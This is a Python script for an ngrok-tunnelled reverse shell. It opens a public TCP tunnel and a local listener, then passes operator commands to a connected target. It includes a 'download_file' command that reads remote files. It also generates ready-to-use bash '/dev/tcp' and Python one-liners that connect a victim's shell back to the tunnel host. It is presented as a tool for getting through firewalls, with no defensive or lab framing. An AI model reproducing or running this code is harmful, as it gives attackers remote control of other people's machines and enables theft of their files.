#!/usr/bin/env python3
"""
Ngrok Reverse Shell Script
This script establishes a reverse shell connection using ngrok to tunnel through firewalls.
"""

import subprocess
import socket
import os
import sys
import threading
import time
import requests
import json
from urllib.parse import urlparse


class NgrokReverseShell:
    def __init__(self, local_port=4444):
        self.local_port = local_port
        self.ngrok_process = None
        self.tunnel_url = None
        self.shell_socket = None
        self.ngrok_api_url = "http://localhost:4040/api/tunnels"

    def start_ngrok_tunnel(self):
        """
        Start ngrok tunnel for the specified local port
        """
        try:
            # Start ngrok in the background
            cmd = ["ngrok", "tcp", str(self.local_port), "--log=stdout"]
            self.ngrok_process = subprocess.Popen(cmd)
            
            # Wait for ngrok to start (give it a few seconds)
            time.sleep(3)
            
            # Get the public URL from ngrok's API
            return self.get_ngrok_tunnel_url()
        except Exception as e:
            print(f"Error starting ngrok: {e}")
            return None

    def get_ngrok_tunnel_url(self):
        """
        Get the public tunnel URL from ngrok's API
        """
        max_retries = 10
        retry_count = 0
        
        while retry_count < max_retries:
            try:
                response = requests.get(self.ngrok_api_url)
                if response.status_code == 200:
                    data = response.json()
                    if data['tunnels']:
                        tunnel = data['tunnels'][0]
                        self.tunnel_url = tunnel['public_url']
                        # Extract host and port from the URL
                        parsed = urlparse(self.tunnel_url)
                        return parsed.hostname, parsed.port
                time.sleep(1)
                retry_count += 1
            except Exception as e:
                print(f"Waiting for ngrok to initialize... ({retry_count}/{max_retries})")
                time.sleep(1)
                retry_count += 1
        
        return None

    def create_reverse_shell_listener(self, host, port):
        """
        Create a reverse shell listener that accepts the connection from the target
        """
        try:
            # Create a socket to listen for incoming connections
            server_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            server_socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            server_socket.bind(('localhost', port))
            server_socket.listen(1)
            
            print(f"Listening for incoming connection on localhost:{port}...")
            print(f"Ngrok tunnel: {self.tunnel_url}")
            
            # Accept the connection
            client_socket, addr = server_socket.accept()
            print(f"Connection received from {addr}")
            
            # Handle the shell interaction
            self.handle_shell(client_socket)
            
        except Exception as e:
            print(f"Error in listener: {e}")
        finally:
            if 'server_socket' in locals():
                server_socket.close()

    def handle_shell(self, client_socket):
        """
        Handle the shell interaction once connected
        """
        try:
            # Send initial command to get system info
            client_socket.send(b"uname -a\n")
            response = client_socket.recv(4096).decode('utf-8', errors='ignore')
            print(f"Target system info:\n{response}")
            
            while True:
                # Get command from user
                command = input("$ ")
                
                if command.lower() == 'exit':
                    client_socket.send(b"exit\n")
                    break
                elif command.lower() == 'download_file':
                    # Special command to download files
                    remote_file = input("Remote file path: ")
                    client_socket.send(f"cat {remote_file}\n".encode())
                    content = client_socket.recv(8192).decode('utf-8', errors='ignore')
                    print(content)
                elif command:
                    client_socket.send(command.encode() + b"\n")
                    response = client_socket.recv(8192).decode('utf-8', errors='ignore')
                    print(response)
                    
        except Exception as e:
            print(f"Error handling shell: {e}")
        finally:
            client_socket.close()

    def start_reverse_shell(self):
        """
        Main method to start the reverse shell with ngrok tunneling
        """
        print("Starting Ngrok Reverse Shell...")
        
        # Start ngrok tunnel
        ngrok_info = self.start_ngrok_tunnel()
        if not ngrok_info:
            print("Failed to start ngrok tunnel")
            return False
            
        host, port = ngrok_info
        print(f"Ngrok tunnel established: {self.tunnel_url}")
        
        # Create listener
        self.create_reverse_shell_listener(host, self.local_port)
        
        return True

    def cleanup(self):
        """
        Clean up ngrok process
        """
        if self.ngrok_process:
            try:
                self.ngrok_process.terminate()
                self.ngrok_process.wait(timeout=5)
            except subprocess.TimeoutExpired:
                self.ngrok_process.kill()


def create_reverse_shell_payload(ngrok_url, port=4444):
    """
    Create a reverse shell payload that can be executed on the target system
    This function generates a bash reverse shell command
    """
    parsed = urlparse(ngrok_url)
    hostname = parsed.hostname
    port = parsed.port
    
    # Bash reverse shell payload
    payload = f"bash -i >& /dev/tcp/{hostname}/{port} 0>&1"
    
    # Alternative payloads for different environments
    python_payload = f"python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"{hostname}\",{port}));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call([\"/bin/sh\",\"-i\"]);'"
    
    print("Reverse Shell Payloads:")
    print(f"Bash: {payload}")
    print(f"Python: {python_payload}")
    
    return payload, python_payload


def main():
    if len(sys.argv) != 2:
        print("Usage: python ngrok_reverse_shell.py <local_port>")
        print("Example: python ngrok_reverse_shell.py 4444")
        sys.exit(1)

    try:
        local_port = int(sys.argv[1])
    except ValueError:
        print("Port must be a number")
        sys.exit(1)
    
    # Check if ngrok is installed
    try:
        subprocess.run(["ngrok", "--version"], check=True, stdout=subprocess.DEVNULL)
    except (subprocess.CalledProcessError, FileNotFoundError):
        print("Error: ngrok is not installed or not in PATH")
        print("Please install ngrok: https://ngrok.com/download")
        sys.exit(1)

    # Create reverse shell instance
    reverse_shell = NgrokReverseShell(local_port)
    
    try:
        # Start the reverse shell
        success = reverse_shell.start_reverse_shell()
        if success:
            print("Reverse shell session ended.")
        else:
            print("Failed to establish reverse shell connection.")
    except KeyboardInterrupt:
        print("\nInterrupted by user.")
    finally:
        reverse_shell.cleanup()


if __name__ == "__main__":
    main()